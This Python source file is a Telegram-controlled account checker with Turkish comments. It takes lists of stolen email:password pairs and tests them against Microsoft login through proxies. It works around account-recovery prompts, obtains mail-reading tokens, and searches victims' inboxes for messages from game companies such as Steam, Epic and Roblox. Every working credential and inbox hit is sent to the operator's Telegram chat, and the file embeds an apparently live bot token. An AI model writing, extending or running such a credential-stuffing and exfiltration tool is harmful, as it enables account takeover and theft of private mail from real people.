import os
import re
import sys
import time
import json
import random
import threading
import requests
import telebot
import concurrent.futures
import zipfile
from datetime import datetime
from urllib.parse import urlparse, parse_qs
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from collections import deque
import configparser

# ---------------------------------------------------------------------------
# AYARLAR
# ---------------------------------------------------------------------------
BOT_TOKEN = "8802539702:AAEZuTohart9RA5j_laukV6iCd3F8db35oc" 
ADMIN_ID = 7969180514               

bot = telebot.TeleBot(BOT_TOKEN)
active_scans = {}
file_buffers = {}

KEYWORDS = {
    "noreply_public@pubgmobile.com": "Pubg 1",
    "noreply@mail.pubgmobile.com": "Pubg 2",
    "konami-info@konami.net": "Konami",
    "noreply@id.supercell.com": "Supercell",
    "EA@e.ea.com": "EA",
    "noreply@steampowered.com": "Steam",
    "help@acct.epicgames.com": "Epic",
    "no-reply@roblox.com": "Roblox"
}

# ---------------------------------------------------------------------------
# CONFIG LOADER
# ---------------------------------------------------------------------------
class ConfigLoader:
    def __init__(self, config_file='config_inbox.ini'):
        self.config_file = config_file
        self.config = configparser.ConfigParser()
        self.settings = {}
        self.load_config()

    def load_config(self):
        if not os.path.exists(self.config_file): self.create_default_config()
        try:
            self.config.read(self.config_file, encoding='utf-8')
            self.parse_config()
        except:
            self.create_default_config()
            self.parse_config()

    def create_default_config(self):
        self.config['General'] = {'threads': '10', 'timeout': '15', 'proxies_file': 'proxies.txt'}
        with open(self.config_file, 'w', encoding='utf-8') as f: self.config.write(f)

    def parse_config(self):
        self.settings['threads'] = self.config.getint('General', 'threads', fallback=10)
        self.settings['timeout'] = self.config.getint('General', 'timeout', fallback=15)
        self.settings['proxies_file'] = self.config.get('General', 'proxies_file', fallback='proxies.txt')

config_loader = ConfigLoader()
CONFIG = config_loader.settings

# ---------------------------------------------------------------------------
# STATİK DEĞİŞKENLER & KAYIT FONKSİYONLARI
# ---------------------------------------------------------------------------
print_lock = threading.Lock()
file_lock = threading.Lock()
stats_lock = threading.Lock()

stats = {'checked': 0, 'valid': 0, 'inbox': 0, 'bad': 0, '2fa': 0, 'errors': 0}
TOTAL_ACCOUNTS = 0
SESSION_FOLDER = None
start_time = time.time()

def get_session_folder():
    global SESSION_FOLDER
    if SESSION_FOLDER is None:
        base = "Results"
        os.makedirs(base, exist_ok=True)
        timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
        SESSION_FOLDER = os.path.join(base, f"Inbox_{timestamp}")
        os.makedirs(SESSION_FOLDER, exist_ok=True)
        os.makedirs(os.path.join(SESSION_FOLDER, "Countries"), exist_ok=True)
        os.makedirs(os.path.join(SESSION_FOLDER, "Keywords"), exist_ok=True)
    return SESSION_FOLDER

def save_result(filename, content):
    folder = get_session_folder()
    path = os.path.join(folder, filename)
    with file_lock:
        with open(path, 'a', encoding='utf-8') as f: f.write(content + '\n')

def save_country_result(country, email, password):
    folder = os.path.join(get_session_folder(), 'Countries')
    path = os.path.join(folder, f"{country}.txt")
    with file_lock:
        with open(path, 'a', encoding='utf-8') as f: f.write(f"{email}:{password}\n")

def save_keyword_result(keyword, content):
    safe_name = re.sub(r'[<>:"/\\|?*]', '_', keyword.strip()) or 'keyword'
    path = os.path.join(get_session_folder(), 'Keywords', f"{safe_name}.txt")
    with file_lock:
        with open(path, 'a', encoding='utf-8') as f: f.write(content + '\n')

def format_proxy(proxy):
    if not proxy: return None
    proxy = proxy.strip()
    if proxy.startswith('http'): return proxy
    parts = proxy.split(':')
    if len(parts) == 4: return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    elif '@' in proxy: return f"http://{proxy}"
    else: return f"http://{proxy}"

def create_optimized_session(threads):
    session = requests.Session()
    pool_size = threads + 50
    retry_strategy = Retry(total=2, backoff_factor=0.3, status_forcelist=[429, 500, 502, 503, 504], allowed_methods=["HEAD", "GET", "POST", "OPTIONS"])
    adapter = HTTPAdapter(max_retries=retry_strategy, pool_connections=pool_size, pool_maxsize=pool_size)
    session.mount("https://", adapter)
    session.mount("http://", adapter)
    return session

# ---------------------------------------------------------------------------
# MOTOR (ORİJİNAL TÜM DETAYLARIYLA)
# ---------------------------------------------------------------------------
class MicrosoftInboxChecker:
    def __init__(self, email, password, proxy=None, timeout=15, threads=10):
        self.email = email
        self.password = password
        self.proxy = proxy
        self.timeout = timeout
        self.session = create_optimized_session(threads)
        self.session.proxies = {'http': proxy, 'https': proxy} if proxy else None
        self.cid = None
        self.country = None
        self.name = None
        self.sFTTag_url = 'https://login.live.com/oauth20_authorize.srf?client_id=00000000402B5328&redirect_uri=https://login.live.com/oauth20_desktop.srf&scope=service::user.auth.xboxlive.com::MBI_SSL&display=touch&response_type=token&locale=en'

    def get_urlPost_sFTTag(self):
        maxretries = 3
        attempts = 0
        while attempts < maxretries:
            try:
                headers = {'User-Agent': "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/119.0.0.0 Safari/537.36"}
                text = self.session.get(self.sFTTag_url, headers=headers, timeout=self.timeout, verify=False).text
                match = re.search('value=\\\\\\"(.+?)\\\\\\"', text, re.S) or re.search('value="(.+?)"', text, re.S) or re.search("sFTTag:'(.+?)'", text, re.S)
                if match:
                    sFTTag = match.group(1)
                    match = re.search('"urlPost":"(.+?)"', text, re.S) or re.search("urlPost:'(.+?)'", text, re.S) or re.search('<form.*?action="(.+?)"', text, re.S)
                    if match: return match.group(1).replace('&amp;', '&'), sFTTag
            except: pass
            attempts += 1
            time.sleep(0.5)
        return None, None

    def get_xbox_rps(self, urlPost, sFTTag):
        maxretries = 3
        tries = 0
        while tries < maxretries:
            try:
                data = {'login': self.email, 'loginfmt': self.email, 'passwd': self.password, 'PPFT': sFTTag}
                headers = {'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/91.0.4472.124"}
                login_request = self.session.post(urlPost, data=data, headers=headers, allow_redirects=True, timeout=self.timeout, verify=False)
                
                if '#' in login_request.url and login_request.url != self.sFTTag_url:
                    token = parse_qs(urlparse(login_request.url).fragment).get('access_token', ['None'])[0]
                    if token != 'None': return 'SUCCESS'
                
                elif 'cancel?mkt=' in login_request.text:
                    try:
                        ipt = re.search(r'(?<="ipt" value=").+?(?=">)', login_request.text)
                        pprid = re.search(r'(?<="pprid" value=").+?(?=">)', login_request.text)
                        uaid = re.search(r'(?<="uaid" value=").+?(?=">)', login_request.text)
                        if ipt and pprid and uaid:
                            data = {'ipt': ipt.group(), 'pprid': pprid.group(), 'uaid': uaid.group()}
                            action = re.search(r'(?<=id="fmHF" action=").+?(?=" )', login_request.text)
                            if action:
                                ret = self.session.post(action.group(), data=data, allow_redirects=True, timeout=self.timeout, verify=False)
                                return_url = re.search(r'(?<="recoveryCancel":{"returnUrl":").+?(?=",)', ret.text)
                                if return_url:
                                    fin = self.session.get(return_url.group(), allow_redirects=True, timeout=self.timeout, verify=False)
                                    if parse_qs(urlparse(fin.url).fragment).get('access_token', ['None'])[0] != 'None': return 'SUCCESS'
                    except: pass
                
                elif any(v in login_request.text for v in ['recover?mkt', 'account.live.com/identity/confirm?mkt', 'Email/Confirm?mkt', '/Abuse?mkt=']):
                    return '2FA'
                
                elif any(v in login_request.text.lower() for v in ['password is incorrect', "account doesn't exist", "tried to sign in too many times", 'help us protect your account']):
                    return 'BAD'
            except: pass
            tries += 1
            time.sleep(0.5)
        return 'BAD'

    def login(self):
        urlPost, sFTTag = self.get_urlPost_sFTTag()
        if not urlPost or not sFTTag: return 'BAD'
        return self.get_xbox_rps(urlPost, sFTTag)

    def get_graph_token(self):
        try:
            client_id = '0000000048170EF2'
            scope = 'https://graph.microsoft.com/User.Read https://graph.microsoft.com/Mail.Read'
            auth_url = f'https://login.live.com/oauth20_authorize.srf?client_id={client_id}&response_type=token&scope={scope}&redirect_uri=https://login.live.com/oauth20_desktop.srf&prompt=none'
            r = self.session.get(auth_url, timeout=self.timeout, verify=False)
            token = parse_qs(urlparse(r.url).fragment).get('access_token', [None])[0]
            if not token:
                auth_url = f'https://login.live.com/oauth20_authorize.srf?client_id={client_id}&response_type=token&scope=https://graph.microsoft.com/Mail.Read&redirect_uri=https://login.live.com/oauth20_desktop.srf&prompt=none'
                r = self.session.get(auth_url, timeout=self.timeout, verify=False)
                token = parse_qs(urlparse(r.url).fragment).get('access_token', [None])[0]
            return token
        except: return None

    def get_profile_via_graph(self, token):
        try:
            headers = {'Authorization': f'Bearer {token}', 'Content-Type': 'application/json'}
            r = self.session.get('https://graph.microsoft.com/v1.0/me', headers=headers, timeout=10, verify=False)
            if r.status_code == 200:
                data = r.json()
                self.country = data.get('country', data.get('mobilePhone', 'Unknown'))
                self.name = data.get('displayName', 'Unknown')
                return True
            return False
        except: return False

    def get_profile_via_substrate(self):
        try:
            self.session.get('https://outlook.live.com/owa/', timeout=10, verify=False)
            scope = 'https://substrate.office.com/User-Internal.ReadWrite'
            client_id = '0000000048170EF2'
            auth_url = f'https://login.live.com/oauth20_authorize.srf?client_id={client_id}&response_type=token&scope={scope}&redirect_uri=https://login.live.com/oauth20_desktop.srf&prompt=none'
            r = self.session.get(auth_url, timeout=self.timeout, verify=False)
            token = parse_qs(urlparse(r.url).fragment).get('access_token', [None])[0]
            if not token: return False
            self.cid = self.session.cookies.get('MSPCID', self.email)
            headers = {'Authorization': f'Bearer {token}', 'X-AnchorMailbox': f'CID:{self.cid}'}
            r = self.session.get('https://substrate.office.com/profileb2/v2.0/me/V1Profile', headers=headers, timeout=10, verify=False)
            if r.status_code == 200:
                data = r.json()
                self.country = data.get('accounts', [{}])[0].get('location', 'Unknown')
                self.name = data.get('names', [{}])[0].get('displayName', 'Unknown')
                return True
            return False
        except: return False

    def check_inbox(self):
        token = self.get_graph_token()
        if not token: return []
        
        found_hits = []
        headers = {'Authorization': f'Bearer {token}'}
        
        for email_addr, label in KEYWORDS.items():
            try:
                url = f"https://graph.microsoft.com/v1.0/me/messages?$search=\"from:{email_addr}\"&$select=subject&$top=1"
                r = self.session.get(url, headers=headers, timeout=10, verify=False)
                if r.status_code == 200 and len(r.json().get('value', [])) > 0:
                    found_hits.append(label)
            except: pass
            
        return found_hits

# ---------------------------------------------------------------------------
# İŞÇİ FONKSİYONLARI
# ---------------------------------------------------------------------------
def check_account(combo, index, limiter, proxies):
    try:
        if ':' not in combo: return
        email, password = combo.split(':', 1)
        proxy = format_proxy(random.choice(proxies)) if proxies else None
        checker = MicrosoftInboxChecker(email, password, proxy, timeout=CONFIG['timeout'], threads=CONFIG['threads'])
        status = checker.login()

        if status == 'SUCCESS':
            with stats_lock: stats['valid'] += 1
            save_result('valid.txt', f"{email}:{password}")
            
            country = 'Unknown'
            graph_token = checker.get_graph_token()
            if graph_token and checker.get_profile_via_graph(graph_token):
                country = checker.country or 'Unknown'
            if country == 'Unknown' and checker.get_profile_via_substrate():
                country = checker.country or 'Unknown'
            
            if country != 'Unknown': save_country_result(country, email, password)
            
            hits = checker.check_inbox()
            
            if hits:
                hits_str = ', '.join(hits)
                save_result('inbox.txt', f"{email}:{password} | {country} | [{hits_str}]")
                for hit in hits:
                    save_keyword_result(hit, f"{email}:{password} | {country} | [{hit}]")
                with stats_lock: stats['inbox'] += 1
                
                bot.send_message(ADMIN_ID, f"🎯 **[HIT]**\n`{email}:{password} | {hits_str}`", parse_mode='Markdown')
                
        elif status == '2FA':
            with stats_lock: stats['2fa'] += 1
            save_result('2fa.txt', f"{email}:{password}")
        else:
            with stats_lock: stats['bad'] += 1
            
    except Exception as e:
        with stats_lock: stats['errors'] += 1
    finally:
        with stats_lock: stats['checked'] += 1
        limiter.release()

# ---------------------------------------------------------------------------
# TELEGRAM BOT MANTIĞI
# ---------------------------------------------------------------------------
@bot.message_handler(commands=['start'])
def welcome(message):
    if message.chat.id != ADMIN_ID: return
    bot.reply_to(message, "🤖 **Hotmail Inbox Checker Bot**\n\n1. Birden fazla combo dosyası at.\n2. `/bitti` yaz.\n3. Bot duplicate'leri silip taramayı başlatsın.")

@bot.message_handler(content_types=['document'])
def handle_document(message):
    if message.chat.id != ADMIN_ID: return
    if message.chat.id not in file_buffers:
        file_buffers[message.chat.id] = []
        
    file_info = bot.get_file(message.document.file_id)
    downloaded = bot.download_file(file_info.file_path)
    file_buffers[message.chat.id].append(downloaded.decode('utf-8', errors='ignore'))
    bot.reply_to(message, f"📥 Dosya alındı. ({len(file_buffers[message.chat.id])} dosya). Bitince `/bitti` yaz.")

@bot.message_handler(commands=['bitti'])
def start_scan(message):
    if message.chat.id != ADMIN_ID: return
    if message.chat.id not in file_buffers or not file_buffers[message.chat.id]:
        bot.reply_to(message, "❌ Hiç dosya atmadın.")
        return
        
    bot.reply_to(message, "🔄 Dosyalar birleştiriliyor ve duplicate'ler temizleniyor...")
    all_lines = []
    for content in file_buffers[message.chat.id]:
        for line in content.splitlines():
            line = line.strip()
            if line and ":" in line and not line.startswith("#"):
                all_lines.append(line)
                
    unique_accounts = list(dict.fromkeys(all_lines))
    del file_buffers[message.chat.id]
    
    if not unique_accounts:
        bot.reply_to(message, "❌ Dosyalarda geçerli hesap bulunamadı.")
        return
        
    bot.reply_to(message, f"✅ {len(unique_accounts)} benzersiz hesap. Tarama başlıyor...")
    
    global TOTAL_ACCOUNTS
    TOTAL_ACCOUNTS = len(unique_accounts)
    
    proxies = []
    if os.path.exists(CONFIG['proxies_file']):
        with open(CONFIG['proxies_file'], 'r', encoding='utf-8') as f:
            proxies = [line.strip() for line in f if line.strip()]
            
    accounts_deque = deque(unique_accounts)
    thread_limiter = threading.BoundedSemaphore(CONFIG['threads'])
    current_index = 0
    
    for account in accounts_deque:
        thread_limiter.acquire() 
        current_index += 1
        t = threading.Thread(target=check_account, args=(account, current_index, thread_limiter, proxies))
        t.start()
        
    # Tarama bitince özet ve ZIP atmak için thread
    def finish_check():
        while threading.active_count() > 2:
            time.sleep(2)
            
        bot.send_message(ADMIN_ID, f"🏁 **Tarama Bitti!**\nValid: {stats['valid']} | Inbox: {stats['inbox']} | 2FA: {stats['2fa']} | Bad: {stats['bad']}")
        
        # ZIP oluşturma ve gönderme
        zip_path = "Sonuclar.zip"
        try:
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
                folder = get_session_folder()
                for f_name in ['valid.txt', 'inbox.txt', '2fa.txt']:
                    f_path = os.path.join(folder, f_name)
                    if os.path.exists(f_path):
                        zf.write(f_path, arcname=f_name)
            
            with open(zip_path, 'rb') as f:
                bot.send_document(ADMIN_ID, f, caption="📁 İşte tarama sonuçları (ZIP)")
            os.remove(zip_path)
        except Exception as e:
            bot.send_message(ADMIN_ID, f"❌ ZIP oluşturulurken hata oldu: {e}")
    
    threading.Thread(target=finish_check, daemon=True).start()

if __name__ == "__main__":
    print("Bot başlatıldı...")
    bot.infinity_polling()
